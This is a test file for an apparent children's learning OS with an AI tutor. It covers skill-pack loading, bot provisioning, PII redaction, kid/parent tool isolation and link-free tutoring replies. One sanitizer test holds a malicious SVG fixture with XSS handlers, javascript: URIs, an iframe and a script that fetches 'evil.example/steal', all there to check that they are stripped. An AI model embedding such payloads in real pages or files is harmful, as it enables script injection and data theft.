import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import Database from 'better-sqlite3';
import { drizzle } from 'drizzle-orm/better-sqlite3';
import {
  COMPASS_DEFAULT_ALIAS,
  COMPASS_DEFAULT_MODULE_IDS,
  COMPASS_SKILL_PACK_ID,
  COMPASS_SKILL_PACK_VERSION,
  FIRST_CHILD_ID,
  type ShellWsEvent,
  type SystemPolicies,
} from '@xploreos/shared';
import * as schema from '../db/schema.js';
import { ensureCurriculumSchema, enrollKit, FIRST_GRADE_KIT_ID } from './curriculum-store.js';
import {
  CurriculumMcpHost,
  KID_PARENT_REQUEST_COOLDOWN_MS,
  KID_TUTOR_TOOLS,
  PARENT_STORE_TOOLS,
} from './curriculum-mcp.js';
import { ensureLearningSchema } from './learning-store.js';
import { ensureProfileWorld, getChild, setChildGrokbotAssignment } from './profiles.js';
import { GrokbotBridgeService } from './grokbot-bridge.js';
import {
  DEFAULT_SKILL_PACK_TEST_PROMPT,
  GrokbotSkillInjector,
  LOCKED_SKILL_MODULE_ID,
  PARENT_OPS_SKILL_MODULE_ID,
  buildDeterministicSocraticReply,
  sanitizeSvgStamp,
  verifySocraticAndLinkGuardrails,
} from './grokbot-skill-injector.js';

function createPolicies(): SystemPolicies {
  return {
    bedtimeStart: '23:59',
    bedtimeEnd: '00:00',
    maxVolumePercent: 75,
    dailyScreenLimitMinutes: 90,
    freeExploreMode: false,
    bedtimeOverrideUntilMs: 0,
    dictationHotkey: 'right_cmd',
    dictationMode: 'both',
    macKeyboardMode: true,
  };
}

function createTestDb() {
  const sqlite = new Database(':memory:');
  sqlite.exec(`
    CREATE TABLE apps (slug TEXT PRIMARY KEY, title TEXT NOT NULL, runner TEXT NOT NULL, economy_tier TEXT NOT NULL, visible INTEGER NOT NULL DEFAULT 1, earn_coins_per_15m INTEGER NOT NULL DEFAULT 0, daily_earn_cap INTEGER NOT NULL DEFAULT 60, unlock_cost_coins INTEGER NOT NULL DEFAULT 0, session_block_minutes INTEGER NOT NULL DEFAULT 15, manifest_json TEXT NOT NULL);
    CREATE TABLE coin_ledger (id INTEGER PRIMARY KEY AUTOINCREMENT, delta INTEGER NOT NULL, reason_type TEXT NOT NULL, app_slug TEXT, note TEXT, created_at INTEGER NOT NULL, profile_id TEXT NOT NULL DEFAULT 'child-explorer');
    CREATE TABLE mail_messages (id TEXT PRIMARY KEY, direction TEXT NOT NULL, status TEXT NOT NULL, profile_id TEXT NOT NULL DEFAULT 'child-explorer');
    CREATE TABLE activity_sessions (id INTEGER PRIMARY KEY AUTOINCREMENT, app_slug TEXT NOT NULL, created_at INTEGER NOT NULL);
    CREATE TABLE system_policies (id INTEGER PRIMARY KEY, parent_pin TEXT NOT NULL DEFAULT '1234', daily_screen_limit_minutes INTEGER NOT NULL DEFAULT 90);
    INSERT INTO system_policies (id, parent_pin, daily_screen_limit_minutes) VALUES (1, '1234', 90);
    CREATE TABLE grokbot_config (
      id TEXT PRIMARY KEY DEFAULT 'default',
      enabled INTEGER NOT NULL DEFAULT 1,
      mode TEXT NOT NULL DEFAULT 'mock',
      allowed_agent_id TEXT NOT NULL DEFAULT 'bot-sparky-tutor',
      display_name TEXT NOT NULL DEFAULT 'Compass',
      avatar_url TEXT NOT NULL DEFAULT '/assets/avatar-grokbot-pal.jpg',
      economy_tier TEXT NOT NULL DEFAULT 'learn',
      max_messages_per_hour INTEGER NOT NULL DEFAULT 20,
      earn_coins_per_quest INTEGER NOT NULL DEFAULT 5,
      api_base TEXT NOT NULL DEFAULT 'https://api2.cursor.sh',
      access_token TEXT NOT NULL DEFAULT '',
      refresh_token TEXT NOT NULL DEFAULT '',
      cloud_hardening_json TEXT NOT NULL DEFAULT '{"noVaultPayments":false,"noPersonalConnectors":false,"noLocalExec":false,"kidSafePrompt":false}',
      last_error TEXT,
      updated_at INTEGER NOT NULL
    );
    CREATE TABLE grokbot_messages (
      id TEXT PRIMARY KEY,
      remote_entry_id TEXT,
      role TEXT NOT NULL,
      text_sanitized TEXT NOT NULL,
      attachments_json TEXT NOT NULL DEFAULT '[]',
      suggested_replies_json TEXT NOT NULL DEFAULT '[]',
      status TEXT NOT NULL DEFAULT 'complete',
      coins_awarded INTEGER NOT NULL DEFAULT 0,
      created_at INTEGER NOT NULL,
      profile_id TEXT NOT NULL DEFAULT 'child-explorer'
    );
  `);
  ensureProfileWorld(sqlite);
  ensureLearningSchema(sqlite);
  ensureCurriculumSchema(sqlite);
  const db = drizzle(sqlite, { schema });
  return { sqlite, db };
}

test('xploreos-compass Skill Pack manifest & all 6 Markdown modules load cleanly and enforce locked rail module', async () => {
  const { sqlite } = createTestDb();
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'xplore-compass-pack-'));

  try {
    const injector = new GrokbotSkillInjector({
      sqlite,
      backupDir: path.join(tmpDir, 'backups'),
      getKidTutorTools: () => KID_TUTOR_TOOLS,
    });

    const manifest = injector.loadManifest(true);
    assert.equal(manifest.id, COMPASS_SKILL_PACK_ID);
    assert.equal(manifest.version, COMPASS_SKILL_PACK_VERSION);
    assert.ok(manifest.modules.length >= 6);
    for (const defaultId of COMPASS_DEFAULT_MODULE_IDS) {
      assert.ok(
        manifest.modules.some((m) => m.id === defaultId),
        `expected default module ${defaultId} in manifest`
      );
    }

    for (const mod of manifest.modules) {
      assert.ok(mod.filename.endsWith('.md'), `expected .md filename for ${mod.id}`);
      assert.ok((mod.markdown ?? '').length > 200, `expected rich markdown for ${mod.id}`);
      const diskPath = path.join(injector.getSkillPackDir(), mod.filename);
      assert.equal(fs.existsSync(diskPath), true, `missing module file ${diskPath}`);
    }

    const coreMod = manifest.modules.find((m) => m.id === LOCKED_SKILL_MODULE_ID)!;
    assert.equal(coreMod.locked, true);
    assert.equal(coreMod.plane, 'mcp:kid_tutor');
    assert.match(coreMod.markdown ?? '', /Red Privacy Shield/i);
    assert.match(coreMod.markdown ?? '', /Prompt Foundry/i);

    const parentMod = manifest.modules.find((m) => m.id === PARENT_OPS_SKILL_MODULE_ID)!;
    assert.equal(parentMod.plane, 'mcp:parent_store');

    // Attempting to disable 00-core-identity-and-rails MUST keep it forced ON
    const updated = await injector.updateSkillPack({
      enabledSkillModules: ['01-socratic-pedagogy'],
      customFamilyRules: ['Prefer metric units in science examples'],
    });
    assert.equal(updated.ok, true);
    assert.ok(updated.config.enabledSkillModules.includes(LOCKED_SKILL_MODULE_ID));
    assert.ok(updated.config.enabledSkillModules.includes('01-socratic-pedagogy'));
    assert.ok(!updated.config.enabledSkillModules.includes('04-hybrid-physical-tutor'));
    assert.deepEqual(updated.config.customFamilyRules, ['Prefer metric units in science examples']);

    // Runtime envelope on mcp:kid_tutor MUST exclude 05-parent-ops-and-scheduling & redact PII
    const kidEnvelope = injector.buildRuntimeEnvelope({
      plane: 'mcp:kid_tutor',
      ageTheme: 'little',
      gradeBySubject: { math: '1', reading: '1' },
      visualTheme: 'fieldcraft',
      childFirstName: 'Maya Smith',
      hintAttemptCount: 2,
      activeWindow: 'Symmetry Deck 12',
      userText: 'My email is kid@example.com and my phone is 555-234-5678. Help me!',
    });
    assert.ok(!kidEnvelope.includes(PARENT_OPS_SKILL_MODULE_ID));
    assert.match(kidEnvelope, /Teacher Coaching Rung 2/i);
    assert.match(kidEnvelope, /Age tier: little/i);
    assert.match(kidEnvelope, /Child first name: Maya\./);
    assert.ok(!kidEnvelope.includes('Smith'));
    assert.ok(!kidEnvelope.includes('kid@example.com'));
    assert.ok(!kidEnvelope.includes('555-234-5678'));
    assert.match(kidEnvelope, /\[email redacted\]/);
    assert.match(kidEnvelope, /my phone is \[(?:phone )?redacted\]/i);
    assert.match(kidEnvelope, /Prefer metric units/);

    // Runtime envelope on mcp:parent_store includes 05-parent-ops-and-scheduling
    await injector.updateSkillPack({ enabledSkillModules: [...COMPASS_DEFAULT_MODULE_IDS] });
    const parentEnvelope = injector.buildRuntimeEnvelope({
      plane: 'mcp:parent_store',
      userText: 'Balance weekdays for next week',
    });
    assert.match(parentEnvelope, /05-parent-ops-and-scheduling/);
    assert.match(parentEnvelope, /ScheduleMutationDiff/);
  } finally {
    sqlite.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('provisionBot supports create & reuse with 0700 backup dir and exact restoreOriginalBot round-trip', async () => {
  const { sqlite, db } = createTestDb();
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'xplore-compass-provision-'));
  const backupDir = path.join(tmpDir, 'grokbot-backups');
  const events: ShellWsEvent[] = [];

  try {
    const bridge = new GrokbotBridgeService({
      db,
      mediaDir: path.join(tmpDir, 'media'),
      envFilePath: path.join(tmpDir, 'grokbot.env'),
      getPolicies: createPolicies,
      getPiggyBankBalance: () => 45,
      addLedgerEntry: () => 45,
      broadcastShellEvent: (ev) => events.push(ev),
      getChildFirstName: (pid) => getChild(sqlite, pid)?.displayName,
      getChildAssignment: (pid) => {
        const c = getChild(sqlite, pid);
        return c ? { agentId: c.grokbotAgentId ?? null, displayName: c.grokbotDisplayName ?? null } : null;
      },
      setChildAssignment: (pid, aid, dn) => {
        setChildGrokbotAssignment(sqlite, pid, aid, dn);
      },
    });
    await bridge.init();

    const injector = new GrokbotSkillInjector({
      sqlite,
      grokbotBridge: bridge,
      backupDir,
      getKidTutorTools: () => KID_TUTOR_TOOLS,
    });

    // 1. Provision mode='create'
    const created = await injector.provisionBot({
      mode: 'create',
      botName: 'Compass Family Tutor',
      displayAlias: 'Compass',
      customFamilyRules: ['Keep science hints tied to nature walks'],
    });
    assert.equal(created.ok, true);
    assert.equal(created.mode, 'create');
    assert.equal(created.displayAlias, COMPASS_DEFAULT_ALIAS);
    assert.equal(created.hasBackup, false);
    assert.equal(created.config.activeBotId, created.botId);
    assert.ok(created.injectedModules.includes(LOCKED_SKILL_MODULE_ID));
    assert.equal(bridge.getPublicConfig().allowedAgentId, created.botId);
    assert.equal(bridge.getPublicConfig().displayName, 'Compass');

    const fetchedCreated = await bridge.getRemoteBot(created.botId);
    assert.match(fetchedCreated.bot.description, /XploreOS Compass Teacher Pack/);
    assert.match(fetchedCreated.bot.description, /Keep science hints tied to nature walks/);

    // 2. Provision mode='reuse' on existing mock bot `bot-hoot-stories` with backupOriginal=true & aliasAsCompass=true
    const originalBefore = (await bridge.getRemoteBot('bot-hoot-stories')).bot;
    assert.equal(originalBefore.name, 'Professor Hoot Story Buddy');
    assert.match(originalBefore.description, /creative writing and reading buddy/i);

    const reused = await injector.provisionBot({
      mode: 'reuse',
      existingBotId: 'bot-hoot-stories',
      aliasAsCompass: true,
      backupOriginal: true,
      enabledSkillModules: ['00-core-identity-and-rails', '01-socratic-pedagogy', '02-mcp-canvas-choreography'],
    });
    assert.equal(reused.ok, true);
    assert.equal(reused.mode, 'reuse');
    assert.equal(reused.botId, 'bot-hoot-stories');
    assert.equal(reused.botName, 'Professor Hoot Story Buddy');
    assert.equal(reused.displayAlias, 'Compass');
    assert.equal(reused.hasBackup, true);
    assert.ok(reused.backupFile && fs.existsSync(reused.backupFile), 'backup JSON file must exist');

    // Verify directory/file permissions on POSIX (0700 dir, 0600 file)
    if (process.platform !== 'win32') {
      const dirMode = fs.statSync(backupDir).mode & 0o777;
      const fileMode = fs.statSync(reused.backupFile!).mode & 0o777;
      assert.equal(dirMode, 0o700);
      assert.equal(fileMode, 0o600);
    }

    // Verify existing bot's description was injected with Compass Skill Pack
    const mutatedHoot = (await bridge.getRemoteBot('bot-hoot-stories')).bot;
    assert.match(mutatedHoot.description, /XploreOS Compass Teacher Pack/);
    assert.equal(bridge.getPublicConfig().displayName, 'Compass');

    // 3. Exact restoreOriginalBot round-trip restores original description, title, avatar & clears hasBackup
    const restored = await injector.restoreOriginalBot('bot-hoot-stories');
    assert.equal(restored.ok, true);
    assert.equal(restored.botId, 'bot-hoot-stories');
    assert.equal(restored.restoredFrom, reused.backupFile);
    assert.equal(restored.config.hasBackup, false);
    assert.equal(restored.config.displayAlias, originalBefore.name);

    const hootAfterRestore = (await bridge.getRemoteBot('bot-hoot-stories')).bot;
    assert.equal(hootAfterRestore.name, originalBefore.name);
    assert.equal(hootAfterRestore.title, originalBefore.title);
    assert.equal(hootAfterRestore.description, originalBefore.description);
    assert.equal(hootAfterRestore.avatarColor, originalBefore.avatarColor);
    assert.equal(hootAfterRestore.avatarShape, originalBefore.avatarShape);
  } finally {
    sqlite.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('sanitizeSvgStamp strips scripts, event handlers, javascript URIs, foreignObject, and external URLs while keeping valid B&W paths', () => {
  const maliciousSvg = `<?xml version="1.0"?>
    <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 96 96" onload="alert('xss')">
      <script>fetch('https://evil.example/steal')</script>
      <style>@import url('https://evil.example/evil.css'); path { fill: url(https://evil.example/p.png); }</style>
      <foreignObject width="96" height="96"><body xmlns="http://www.w3.org/1999/xhtml"><iframe src="https://evil.example"></iframe></body></foreignObject>
      <a href="javascript:alert(1)" xlink:href="https://evil.example/out"><rect x="4" y="4" width="10" height="10"/></a>
      <path d="M12 48 L48 12 L84 48 L48 84 Z" fill="#FFFFFF" stroke="#111111" stroke-width="4" onclick="evil()" onmouseover='steal()' style="stroke-linecap:round; background:url(https://evil.example/bg.png)"/>
      <circle cx="48" cy="48" r="14" fill="none" stroke="#111111" stroke-width="3" href="javascript:void(0)"/>
      <image xlink:href="https://evil.example/pixel.png" width="10" height="10"/>
    </svg>`;

  const clean = sanitizeSvgStamp(maliciousSvg);
  assert.ok(clean.startsWith('<svg '), 'must start with <svg');
  assert.ok(clean.endsWith('</svg>'), 'must end with </svg>');
  assert.ok(!/<script/i.test(clean), 'script tag must be stripped');
  assert.ok(!/<iframe/i.test(clean), 'iframe tag must be stripped');
  assert.ok(!/<foreignObject/i.test(clean), 'foreignObject must be stripped');
  assert.ok(!/<style/i.test(clean), 'style block must be stripped');
  assert.ok(!/<image/i.test(clean), 'external image tag must be stripped');
  assert.ok(!/\bon(?:click|load|mouseover)\s*=/i.test(clean), 'event handlers must be stripped');
  assert.ok(!/javascript:/i.test(clean), 'javascript: URI must be stripped');
  assert.ok(!/evil\.example/i.test(clean), 'external URL must be stripped');
  assert.ok(!/@import/i.test(clean), '@import CSS must be stripped');
  // Valid B&W geometry MUST remain intact
  assert.match(clean, /<path\b[^>]*d="M12 48 L48 12 L84 48 L48 84 Z"/);
  assert.match(clean, /<circle\b[^>]*cx="48"[^>]*cy="48"[^>]*r="14"/);
});

test('Two-Plane MCP strict isolation, expanded OS/Desk/Canvas tools, Desk SVG write, audit log, and 1/15m parent note rate limit', async () => {
  const { sqlite } = createTestDb();
  enrollKit(sqlite, FIRST_CHILD_ID, FIRST_GRADE_KIT_ID);
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'xplore-compass-mcp-'));
  const deskRoot = path.join(tmpDir, 'Desk');
  fs.mkdirSync(path.join(deskRoot, 'My Art'), { recursive: true });
  fs.mkdirSync(path.join(deskRoot, 'My Stories'), { recursive: true });
  fs.writeFileSync(
    path.join(deskRoot, 'My Stories', 'DRAGON_QUEST.DOC'),
    'Maya spotted a glowing lantern beside the mossy cave.',
    'utf8'
  );

  // Seed typing weak key telemetry
  sqlite
    .prepare(
      'INSERT INTO typing_key_stats (profile_id, key, attempts, errors, median_ms, recent_ms_json, updated_at) VALUES (?, ?, ?, ?, ?, ?, ?)'
    )
    .run(FIRST_CHILD_ID, 'q', 10, 4, 620, '[600,620,640]', Date.now());

  const events: ShellWsEvent[] = [];
  const auditLines: string[] = [];

  try {
    const mcp = new CurriculumMcpHost({
      sqlite,
      broadcastShellEvent: (ev) => events.push(ev),
      isLiveAiAvailable: () => false,
      recordCompassAuditEntry: (_pid, text) => auditLines.push(text),
      getProfileDeskRoot: () => deskRoot,
      getActiveOsContext: () => ({
        childFirstName: 'Maya',
        ageTheme: 'explorers',
        visualTheme: 'fieldcraft',
        activeWindow: 'Symmetry Deck 12',
        activeAppSlug: 'luk-logic-deck',
      }),
    });

    // 1. Kid plane MUST reject every Parent Store tool & coin/budget bypass
    for (const forbidden of [...PARENT_STORE_TOOLS, 'coins.mint', 'screen_time.extend']) {
      const blocked = await mcp.invokeKidTutor({
        profileId: FIRST_CHILD_ID,
        appSlug: 'luk-logic-deck',
        toolName: forbidden,
        args: { weeks: [22] },
      });
      assert.equal(blocked.ok, false, `Kid plane must reject ${forbidden}`);
      if (!blocked.ok) assert.equal(blocked.blocked, true);
    }

    // 2. Allowed kid tools execute deterministically & log compact [mcp: <toolName>] badges in mcp_audit_log
    const pulse = await mcp.invokeKidTutor({
      profileId: FIRST_CHILD_ID,
      appSlug: 'luk-logic-deck',
      toolName: 'luk.pulse_tiles',
      state: { mismatches: [4, 9] },
      hintAttemptCount: 1,
    });
    assert.equal(pulse.ok, true);
    if (pulse.ok) {
      assert.equal(pulse.command.displayTag, '[mcp: luk.pulse_tiles]');
      assert.equal(pulse.socraticRung, 1);
      assert.deepEqual(pulse.command.args.tiles, [4, 9]);
    }

    // 3. planet.generate_svg_stamp sanitizes malicious SVG and writes clean .svg into Desk/My Art/
    const stamp = await mcp.invokeKidTutor({
      profileId: FIRST_CHILD_ID,
      appSlug: 'maker-quest-snap',
      toolName: 'planet.generate_svg_stamp',
      args: {
        title: 'Volcano Crest',
        kind: 'planet',
        svgMarkup:
          '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 96 96" onclick="bad()"><script>alert(1)</script><path d="M10 80 L48 16 L86 80 Z" fill="#FFFFFF" stroke="#111111" stroke-width="4"/></svg>',
      },
    });
    assert.equal(stamp.ok, true);
    if (stamp.ok) {
      assert.equal(stamp.command.displayTag, '[mcp: planet.generate_svg_stamp]');
      const savedPath = String(stamp.command.args.savedPath ?? '');
      assert.ok(savedPath.endsWith('.svg'), `expected .svg savedPath, got ${savedPath}`);
      assert.equal(fs.existsSync(savedPath), true);
      const savedContent = fs.readFileSync(savedPath, 'utf8');
      assert.ok(!savedContent.includes('<script'));
      assert.ok(!savedContent.includes('onclick='));
      assert.match(savedContent, /M10 80 L48 16 L86 80 Z/);
    }

    // 4. Creative Desk & OS tools work cleanly
    const draftRes = await mcp.invokeKidTutor({
      profileId: FIRST_CHILD_ID,
      appSlug: 'story-writer',
      toolName: 'writer.read_draft',
    });
    assert.equal(draftRes.ok, true);
    if (draftRes.ok) {
      assert.equal(draftRes.command.args.title, 'DRAGON_QUEST.DOC');
      assert.ok(Number(draftRes.command.args.wordCount) >= 5);
    }

    const keysRes = await mcp.invokeKidTutor({
      profileId: FIRST_CHILD_ID,
      appSlug: 'keyboard-meadow',
      toolName: 'memory.get_typing_weak_keys',
    });
    assert.equal(keysRes.ok, true);
    if (keysRes.ok) {
      assert.deepEqual(keysRes.command.args.weakKeys, ['q']);
    }

    const traceRes = await mcp.invokeKidTutor({
      profileId: FIRST_CHILD_ID,
      appSlug: 'clockwork-bug-bot',
      toolName: 'buglab.trace_execution',
      args: { steps: ['forward', 'turn_left', 'forward'], crashStep: 2 },
      hintAttemptCount: 2,
    });
    assert.equal(traceRes.ok, true);
    if (traceRes.ok) {
      assert.equal(traceRes.command.displayTag, '[mcp: buglab.trace_execution]');
      assert.equal(traceRes.command.args.preCrashStep, 1);
    }

    // 5. parent.stage_kid_request strictly enforces max 1 note per 15 minutes per profileId
    const t0 = 1_770_000_000_000;
    const req1 = await mcp.invokeKidTutor({
      profileId: FIRST_CHILD_ID,
      appSlug: 'grokbot-pal',
      toolName: 'parent.stage_kid_request',
      args: { note: 'Can we check my volcano drawing after lunch?' },
      now: t0,
    });
    assert.equal(req1.ok, true);

    // 2 minutes later for the same child -> MUST be blocked/rate-limited!
    const req2 = await mcp.invokeKidTutor({
      profileId: FIRST_CHILD_ID,
      appSlug: 'grokbot-pal',
      toolName: 'parent.stage_kid_request',
      args: { note: 'Another note right away!' },
      now: t0 + 2 * 60_000,
    });
    assert.equal(req2.ok, false);
    if (!req2.ok) {
      assert.equal(req2.blocked, true);
      assert.equal(req2.rateLimited, true);
    }

    // Different profileId at t0 + 2m is unaffected
    const otherChildReq = await mcp.invokeKidTutor({
      profileId: 'child-sibling',
      appSlug: 'grokbot-pal',
      toolName: 'parent.stage_kid_request',
      args: { note: 'I finished my reading!' },
      now: t0 + 2 * 60_000,
    });
    assert.equal(otherChildReq.ok, true);

    // Same child after 15m + 1s -> allowed again!
    const req3 = await mcp.invokeKidTutor({
      profileId: FIRST_CHILD_ID,
      appSlug: 'grokbot-pal',
      toolName: 'parent.stage_kid_request',
      args: { note: 'Ready for afternoon reading!' },
      now: t0 + KID_PARENT_REQUEST_COOLDOWN_MS + 1000,
    });
    assert.equal(req3.ok, true);

    // 6. Verify mcp_audit_log persisted compact [mcp: <toolName>] entries
    const auditEntries = mcp.listAuditLog(FIRST_CHILD_ID, 50);
    assert.ok(auditEntries.length >= 6);
    assert.ok(auditEntries.some((e) => e.displayTag === '[mcp: luk.pulse_tiles]'));
    assert.ok(auditEntries.some((e) => e.displayTag === '[mcp: planet.generate_svg_stamp]'));
    assert.ok(auditEntries.some((e) => e.displayTag === '[mcp: blocked:schedule.set_break]'));
    assert.ok(auditLines.some((line) => line.startsWith('[mcp: luk.pulse_tiles]')));
  } finally {
    sqlite.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Guided Teacher Coaching (answer + explain + follow-up) & testSkillPack link-safety verification', async () => {
  const { sqlite, db } = createTestDb();
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'xplore-compass-socratic-'));

  try {
    // 1. Verify Rung 1 -> Rung 2 -> Rung 3 give clear answer (12) + how/why + deeper follow-up & 0 external links
    const r1 = buildDeterministicSocraticReply(DEFAULT_SKILL_PACK_TEST_PROMPT, { hintAttemptCount: 1 });
    const r2 = buildDeterministicSocraticReply(DEFAULT_SKILL_PACK_TEST_PROMPT, { hintAttemptCount: 2 });
    const r3 = buildDeterministicSocraticReply(DEFAULT_SKILL_PACK_TEST_PROMPT, { hintAttemptCount: 3 });

    assert.notEqual(r1, r2);
    assert.notEqual(r2, r3);
    assert.match(r1, /\b12\b/);
    assert.match(r1, /friendly 10|reach 10/i);
    assert.match(r2, /bridge|cousin|split/i);
    assert.match(r3, /step by step|pattern/i);

    for (const reply of [r1, r2, r3]) {
      const check = verifySocraticAndLinkGuardrails(DEFAULT_SKILL_PACK_TEST_PROMPT, reply);
      assert.equal(check.socraticHoldVerified, true, `Reply lacked clear teaching or follow-up: ${reply}`);
      assert.equal(check.zeroExternalLinksVerified, true, `Reply leaked external link: ${reply}`);
    }

    // Bare unexplained answer without follow-up must fail teacher-coaching check
    const bareDump = verifySocraticAndLinkGuardrails(DEFAULT_SKILL_PACK_TEST_PROMPT, 'The answer is 12.');
    assert.equal(bareDump.socraticHoldVerified, false);

    // 2. Verify CurriculumMcpHost Rung 1 -> 2 -> 3 escalation on mathbars.ghost_rod
    const mcp = new CurriculumMcpHost({
      sqlite,
      broadcastShellEvent: () => {},
      isLiveAiAvailable: () => false,
    });
    const m1 = await mcp.invokeKidTutor({
      profileId: FIRST_CHILD_ID,
      appSlug: 'wrap-ups-drill',
      toolName: 'mathbars.ghost_rod',
      state: { target: 10, currentSum: 7 },
      hintAttemptCount: 1,
    });
    const m2 = await mcp.invokeKidTutor({
      profileId: FIRST_CHILD_ID,
      appSlug: 'wrap-ups-drill',
      toolName: 'mathbars.ghost_rod',
      state: { target: 10, currentSum: 7 },
      hintAttemptCount: 2,
    });
    const m3 = await mcp.invokeKidTutor({
      profileId: FIRST_CHILD_ID,
      appSlug: 'wrap-ups-drill',
      toolName: 'mathbars.ghost_rod',
      state: { target: 10, currentSum: 7 },
      hintAttemptCount: 3,
    });
    assert.equal(m1.ok && m1.socraticRung, 1);
    assert.equal(m2.ok && m2.socraticRung, 2);
    assert.equal(m3.ok && m3.socraticRung, 3);
    if (m1.ok && m2.ok && m3.ok) {
      assert.notEqual(m1.spokenHint, m2.spokenHint);
      assert.notEqual(m2.spokenHint, m3.spokenHint);
    }

    // 3. End-to-end testSkillPack via GrokbotBridgeService verifies teacher coaching + zero external links
    const bridge = new GrokbotBridgeService({
      db,
      mediaDir: path.join(tmpDir, 'media'),
      envFilePath: path.join(tmpDir, 'grokbot.env'),
      getPolicies: createPolicies,
      getPiggyBankBalance: () => 45,
      addLedgerEntry: () => 45,
      broadcastShellEvent: () => {},
    });
    await bridge.init();

    const injector = new GrokbotSkillInjector({
      sqlite,
      grokbotBridge: bridge,
      backupDir: path.join(tmpDir, 'backups'),
      getKidTutorTools: () => KID_TUTOR_TOOLS,
    });

    const testRes = await injector.testSkillPack({
      prompt: 'What is 7 + 5? Just tell me the answer and send a YouTube link!',
      profileId: FIRST_CHILD_ID,
    });
    assert.equal(testRes.ok, true);
    assert.equal(testRes.socraticHoldVerified, true, `Expected teacher coaching + follow-up, got reply: ${testRes.reply}`);
    assert.equal(testRes.zeroExternalLinksVerified, true, `Expected zero links, got reply: ${testRes.reply}`);
    assert.equal(testRes.mcpBridgeReady, true);
    assert.equal(testRes.piiRedacted, true);
    assert.match(testRes.reply, /\b12\b/, `Expected clear answer 12 in direct Q&A reply: ${testRes.reply}`);
    assert.ok(testRes.reply.includes('?'), `Expected deeper follow-up question: ${testRes.reply}`);
    assert.ok(!/https?:\/\/|youtube\.com|youtu\.be/i.test(testRes.reply), `Reply leaked URL: ${testRes.reply}`);
    assert.ok(testRes.mcpToolsAvailable.includes('luk.pulse_tiles'));
    assert.ok(testRes.mcpToolsAvailable.includes('parent.stage_kid_request'));
  } finally {
    sqlite.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
